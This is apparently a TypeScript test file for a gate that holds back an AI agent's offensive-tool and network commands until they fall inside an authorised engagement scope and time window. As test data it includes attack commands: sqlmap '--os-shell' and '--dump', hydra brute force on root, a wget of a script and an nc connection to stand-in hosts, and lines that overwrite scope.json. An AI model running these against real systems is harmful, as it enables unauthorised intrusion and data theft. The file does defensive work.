/**
 * Engagement scope (engagement.ts): offensive tools ask without a scope file and when aimed outside it.
 * Every command string below is test DATA — parsed/judged, never run.
 */
import { test } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { inHours, inScope, judgeScope, offensiveCalls, readScope, scopePath, targetsOf, type ScopeRead } from "./engagement.ts";
import { runGate } from "./gate.ts";
import { Ledger } from "./ledger.ts";
import { decide, DEFAULT_POLICY, type Policy } from "./policy.ts";
import { rmTree } from "./fs.testkit.ts";

const ok = (targets: string[], extra: Record<string, unknown> = {}): ScopeRead => ({ kind: "ok", scope: { v: 1, targets, until: null, outside: "ask", note: null, network: false, hours: null, ...extra } as never });
const NONE: ScopeRead = { kind: "none" };
const NOW = Date.parse("2026-12-22T12:00:00Z");
const act = (cmd: string, read: ScopeRead, now = NOW) => judgeScope(cmd, read, now).verdict?.action ?? "allow";

test("command position only: a scanner named in prose, a path or a package is not a call", () => {
  for (const c of ["echo nmap", "man nmap", "apt install nmap", "which sqlmap", "git commit -m 'sqlmap notes'", "cat nmap.txt", "ls ./nmap-results", "grep hydra README.md", "npm run nmapper"])
    assert.deepEqual(offensiveCalls(c), [], c);
  assert.equal(act("echo nmap 10.0.0.1", NONE), "allow");
});

test("command position: found behind sudo, env, timeout, a path, a pipe, a subshell and bash -c", () => {
  for (const c of ["nmap 10.0.0.5", "sudo nmap -sS 10.0.0.5", "sudo -n env X=1 nmap 10.0.0.5", "timeout 60 nmap 10.0.0.5", "/usr/bin/nmap 10.0.0.5",
    "echo x | nmap 10.0.0.5", "(nmap 10.0.0.5)", "bash -c \"nmap 10.0.0.5\"", "cd /tmp && nmap 10.0.0.5", "proxychains4 -q nmap 10.0.0.5", "FOO=1 nmap 10.0.0.5", "x=$(nmap 10.0.0.5)"])
    assert.equal(offensiveCalls(c)[0]?.tool, "nmap", c);
});

test("no scope file: every offensive call asks; a corrupt file or an expired scope counts as none", () => {
  for (const c of ["nmap -sV 10.0.0.5", "sqlmap -u https://shop.example.com/?id=1", "hydra -l admin -P pw.txt ssh://10.0.0.5", "masscan 10.0.0.0/24 -p80", "nuclei -u https://a.example.com"])
    assert.equal(act(c, NONE), "ask", c);
  assert.equal(act("nmap 10.0.0.5", { kind: "corrupt" }), "ask");
  assert.equal(act("nmap 10.0.0.5", ok(["10.0.0.5"], { until: "2026-12-22T11:00:00Z" })), "ask", "expired");
  assert.equal(act("nmap 10.0.0.5", ok(["10.0.0.5"], { until: "2026-12-22T13:00:00Z" })), "allow", "still valid");
});

test("targets: IP, CIDR, range, host, URL host with port and path, user@host; files and flags are not targets", () => {
  assert.deepEqual(targetsOf("-sV -p 1-1000 10.0.0.5 scanme.example.com").targets, ["10.0.0.5", "scanme.example.com"]);
  assert.deepEqual(targetsOf("-u https://Shop.Example.com:8443/a/b?id=1 --level 3").targets, ["shop.example.com"]);
  assert.deepEqual(targetsOf("10.0.0.0/24 10.0.1.1-20 -oX out.xml -iL hosts.txt").targets, ["10.0.0.0/24", "10.0.1.1-20"]);
  assert.equal(targetsOf("-iL hosts.txt").unknown, true);
  assert.equal(targetsOf("$TARGET").unknown, true);
  assert.equal(targetsOf("--url=https://t.example.org/x").targets[0], "t.example.org");
  assert.deepEqual(targetsOf("-w words.txt -o scan.json").targets, []);
});

test("scope match: exact, *.domain (subdomains only), CIDR, ranges need both ends in, a wider CIDR is outside", () => {
  const e = ["10.0.0.0/24", "*.lab.example.com", "10.9.9.9", "app.example.com"];
  assert.equal(inScope("10.0.0.77", e), true);
  assert.equal(inScope("10.0.1.77", e), false);
  assert.equal(inScope("10.9.9.9", e), true);
  assert.equal(inScope("a.lab.example.com", e), true);
  assert.equal(inScope("lab.example.com", e), false);
  assert.equal(inScope("evil-lab.example.com", e), false);
  assert.equal(inScope("lab.example.com.evil.net", e), false);
  assert.equal(inScope("app.example.com", e), true);
  assert.equal(inScope("www.app.example.com", e), false);
  assert.equal(inScope("10.0.0.10-20", e), true);
  assert.equal(inScope("10.0.0.200-300", e), false);
  assert.equal(inScope("10.0.0.0/25", e), true);
  assert.equal(inScope("10.0.0.0/16", e), false);
});

test("with a scope: in scope allows, outside asks (deny when the file says so), unknown asks", () => {
  const s = ok(["10.0.0.0/24", "*.lab.example.com"]);
  assert.equal(act("nmap -sV 10.0.0.9", s), "allow");
  assert.equal(act("nmap -sV 10.0.0.9 10.0.5.9", s), "ask", "one outside target is enough");
  assert.equal(act("sqlmap -u https://x.lab.example.com/?id=1 --batch", s), "allow");
  assert.equal(act("nikto -h evil.example.net", s), "ask");
  assert.equal(act("nikto -h evil.example.net", ok(["10.0.0.0/24"], { outside: "deny" })), "deny");
  assert.equal(act("nmap -iL hosts.txt", s), "ask");
  assert.equal(act("nmap $TARGET", s), "ask");
  assert.equal(act("nmap", s), "ask", "no target at all");
  const r = judgeScope("nmap 10.0.0.9 10.0.5.9", s, NOW);
  assert.match(r.verdict!.reason, /10\.0\.5\.9/);
  assert.deepEqual(r.receipts[0], { tool: "nmap", targets: ["10.0.0.9", "10.0.5.9"], verdict: "ask: outside scope" });
});

test("in scope but destructive still asks", () => {
  const s = ok(["10.0.0.0/24", "*.lab.example.com"]);
  for (const c of ["sqlmap -u https://a.lab.example.com/?id=1 --os-shell", "sqlmap -u https://a.lab.example.com/?id=1 --dump", "hydra -l root -P pw.txt ssh://10.0.0.9",
    "msfconsole -q -x 'use exploit/x; set RHOSTS 10.0.0.9; run'", "nmap --script=exploit 10.0.0.9", "nmap --script brute,vuln 10.0.0.9"])
    assert.equal(act(c, s), "ask", c);
  assert.equal(act("nmap -sV --script=banner 10.0.0.9", s), "allow");
  assert.equal(act("sqlmap -u https://a.lab.example.com/?id=1 --batch --dbs", s), "allow");
});

test("a deny and an ask in one line: the deny wins; a harmless line is never touched", () => {
  const s = ok(["10.0.0.0/24"], { outside: "deny" });
  assert.equal(act("nmap 10.0.0.9; nmap 8.8.8.8", s), "deny");
  assert.equal(judgeScope("ls -la && git status", s).receipts.length, 0);
});

test("readScope: missing, valid, bad shape, bad time; large input stays fast", () => {
  const home = mkdtempSync(join(tmpdir(), "og-scope-"));
  try {
    assert.equal(readScope(home).kind, "none");
    writeFileSync(scopePath(home), JSON.stringify({ targets: ["10.0.0.0/24", " Lab.Example.com "], until: "2026-12-31T00:00:00Z", outside: "deny" }));
    const r = readScope(home);
    assert.equal(r.kind, "ok");
    if (r.kind === "ok") assert.deepEqual(r.scope.targets, ["10.0.0.0/24", "lab.example.com"]);
    for (const bad of ["{", "[]", JSON.stringify({ targets: "x" }), JSON.stringify({ targets: [1] }), JSON.stringify({ targets: [], until: "tomorrow" }), JSON.stringify({ targets: [], outside: "allow" })]) {
      writeFileSync(scopePath(home), bad);
      assert.equal(readScope(home).kind, "corrupt", bad);
    }
  } finally { rmTree(home); }
  const t0 = Date.now();
  judgeScope(`nmap ${"10.0.0.1 ".repeat(2000)}`, ok(["10.0.0.0/24"]));
  judgeScope(`${"a;".repeat(10000)} nmap`, NONE);
  judgeScope(`nmap ${"x".repeat(19000)}`, NONE);
  assert.ok(Date.now() - t0 < 2000, "bounded work");
});

test("the built-in policy is untouched by the scope: no rule matches a scanner, only the gate's scope check asks", () => {
  assert.equal(decide(DEFAULT_POLICY, "Bash", { command: "nmap 10.0.0.5" }).action, "allow");
});

test("writing scope.json from the shell asks (governance state)", () => {
  for (const c of ["echo '{}' > ~/.opengate/scope.json", "rm $OPENGATE_HOME/scope.json", "cp /tmp/x ~/.opengate/scope.json"])
    assert.notEqual(decide(DEFAULT_POLICY, "Bash", { command: c }).action, "allow", c);
});

// ---- the gate ----------------------------------------------------------------------------------

const raw = (command: string, cwd: string, mode = "bypassPermissions") =>
  JSON.stringify({ session_id: "s1", hook_event_name: "PreToolUse", cwd, tool_name: "Bash", tool_input: { command }, permission_mode: mode });
const verdict = (o: { stdout: string }) => JSON.parse(o.stdout).hookSpecificOutput as { permissionDecision: string; permissionDecisionReason: string };

test("gate: no scope file asks, the approver's yes goes through, a scope allows in-scope and leaves a target receipt; scope absent changes nothing", async () => {
  const dir = mkdtempSync(join(tmpdir(), "og-scope-gate-"));
  const ledger = new Ledger(join(dir, "ledger.db"));
  try {
    const allowAll: Policy = { version: 1, default: "allow", rules: [] };
    let asked = 0;
    const yes = { available: () => true, ask: async (q: { reason: string }) => { asked++; assert.match(q.reason, /scope/); return { approved: true, via: "telegram" as const, detail: "yes" }; } };
    const base = { policy: allowAll, ledger, approver: yes };
    // not read at all (tests, proxies): untouched
    assert.equal(verdict(await runGate(raw("nmap 10.0.0.5", dir), base)).permissionDecision, "allow");
    assert.equal(asked, 0);
    // no scope file: asks
    const a = await runGate(raw("nmap 10.0.0.5", dir), { ...base, scope: NONE });
    assert.equal(asked, 1);
    assert.equal(verdict(a).permissionDecision, "allow", "the operator said yes");
    // refused when nobody can answer
    const noOne = await runGate(raw("nmap 10.0.0.5", dir), { policy: allowAll, ledger, scope: NONE });
    assert.equal(verdict(noOne).permissionDecision === "allow", false);
    // in scope: no ask
    const inS = await runGate(raw("nmap 10.0.0.5", dir), { ...base, scope: ok(["10.0.0.0/24"]) });
    assert.equal(verdict(inS).permissionDecision, "allow");
    assert.equal(asked, 1, "in scope did not ask");
    // outside + deny
    const out = await runGate(raw("nmap 8.8.8.8", dir), { ...base, scope: ok(["10.0.0.0/24"], { outside: "deny" }) });
    assert.equal(verdict(out).permissionDecision, "deny");
    assert.match(verdict(out).permissionDecisionReason, /8\.8\.8\.8/);
    // a normal command is not touched
    assert.equal(verdict(await runGate(raw("ls", dir), { ...base, scope: NONE })).permissionDecision, "allow");
    // a policy deny is never loosened
    const denyAll: Policy = { version: 1, default: "allow", rules: [{ tool: "Bash", action: "deny", argMatches: { command: "." }, reason: "no" }] };
    assert.equal(verdict(await runGate(raw("nmap 10.0.0.5", dir), { policy: denyAll, ledger, scope: ok(["10.0.0.0/24"]) })).permissionDecision, "deny");
    const receipts = ledger.ofTypeAfter("GateDecision", 0).map((e) => JSON.parse(e.payload ?? "{}") as { scope?: Array<{ tool: string; targets: string[]; verdict: string }> });
    const withScope = receipts.filter((p) => p.scope);
    assert.ok(withScope.some((p) => p.scope![0]!.targets.includes("10.0.0.5") && p.scope![0]!.verdict === "in scope"), "every target aimed at is on the receipt");
    assert.ok(withScope.some((p) => p.scope![0]!.verdict === "ask: no scope file"));
  } finally { ledger.close(); rmTree(dir); }
});

// ---- network tools (opt-in) and hours -------------------------------------------------------------

const net = (targets: string[], extra: Record<string, unknown> = {}): ScopeRead => ok(targets, { network: true, ...extra });

test("network tools: off unless the file opts in; with it, a host outside scope asks, loopback and aliases do not", () => {
  const targets = ["10.0.0.0/24", "*.lab.example.com", "api.example.com"];
  for (const c of ["curl https://evil.example.net/x", "ssh root@8.8.8.8", "scp ./a.txt user@203.0.113.9:/tmp/", "wget http://evil.example.net/p.sh", "nc 203.0.113.9 4444", "rsync -a ./d host.evil.net:/srv/", "sudo curl -s https://evil.example.net"]) {
    assert.equal(act(c, ok(targets)), "allow", `opt-in off: ${c}`);
    assert.equal(act(c, NONE), "allow", `no file: ${c}`);
    assert.equal(act(c, net(targets)), "ask", `opt-in on: ${c}`);
  }
  for (const c of ["curl https://api.example.com/v1", "ssh deploy@10.0.0.9 uptime", "curl http://localhost:3000/health", "curl http://127.0.0.1:8080", "ssh prod", "curl -s https://x.lab.example.com | jq .", "scp a.txt deploy@10.0.0.4:/srv/"])
    assert.equal(act(c, net(targets)), "allow", c);
  assert.equal(act("curl https://evil.example.net", net(targets, { outside: "deny" })), "deny");
  assert.equal(act("echo curl https://evil.example.net; cat curl.txt", net(targets)), "allow", "prose is not a call");
});

test("network tools: expired scope or none leaves them alone (they are not offensive tools); receipts name the host", () => {
  assert.equal(act("curl https://evil.example.net", net(["10.0.0.0/24"], { until: "2026-12-22T11:00:00Z" })), "allow");
  const r = judgeScope("curl https://api.example.com/v1 && curl https://evil.example.net", net(["api.example.com"]), NOW);
  assert.deepEqual(r.receipts.map((x) => x.verdict), ["in scope", "ask: outside scope"]);
  assert.deepEqual(r.receipts[1]!.targets, ["evil.example.net"]);
});

test("hours: outside the UTC window every governed call asks; the window may wrap midnight; bad values are a corrupt file", () => {
  const day = net(["10.0.0.0/24", "api.example.com"], { hours: { from: 8 * 60, to: 18 * 60 } });
  const at = (h: string) => Date.parse(`2026-12-22T${h}:00Z`);
  assert.equal(act("nmap 10.0.0.9", day, at("09:30")), "allow");
  assert.equal(act("nmap 10.0.0.9", day, at("18:00")), "ask", "end is exclusive");
  assert.equal(act("nmap 10.0.0.9", day, at("03:00")), "ask");
  assert.equal(act("curl https://api.example.com", day, at("03:00")), "ask");
  assert.equal(act("curl https://api.example.com", day, at("12:00")), "allow");
  assert.match(judgeScope("nmap 10.0.0.9", day, at("03:00")).verdict!.reason, /hours \(UTC 08:00-18:00\)/);
  const night = ok(["10.0.0.0/24"], { hours: { from: 22 * 60, to: 6 * 60 } });
  assert.equal(act("nmap 10.0.0.9", night, at("23:00")), "allow");
  assert.equal(act("nmap 10.0.0.9", night, at("05:59")), "allow");
  assert.equal(act("nmap 10.0.0.9", night, at("12:00")), "ask");
  assert.equal(inHours(100, { from: 5, to: 5 }), true);
  const home = mkdtempSync(join(tmpdir(), "og-scope-h-"));
  try {
    writeFileSync(scopePath(home), JSON.stringify({ targets: ["10.0.0.0/24"], hours: "08:00-18:00", network: true }));
    const r = readScope(home);
    assert.ok(r.kind === "ok" && r.scope.network && r.scope.hours!.from === 480 && r.scope.hours!.to === 1080);
    for (const bad of [{ hours: "8-18" }, { hours: "25:00-26:00" }, { hours: 5 }, { network: "yes" }]) {
      writeFileSync(scopePath(home), JSON.stringify({ targets: [], ...bad }));
      assert.equal(readScope(home).kind, "corrupt", JSON.stringify(bad));
    }
  } finally { rmTree(home); }
});
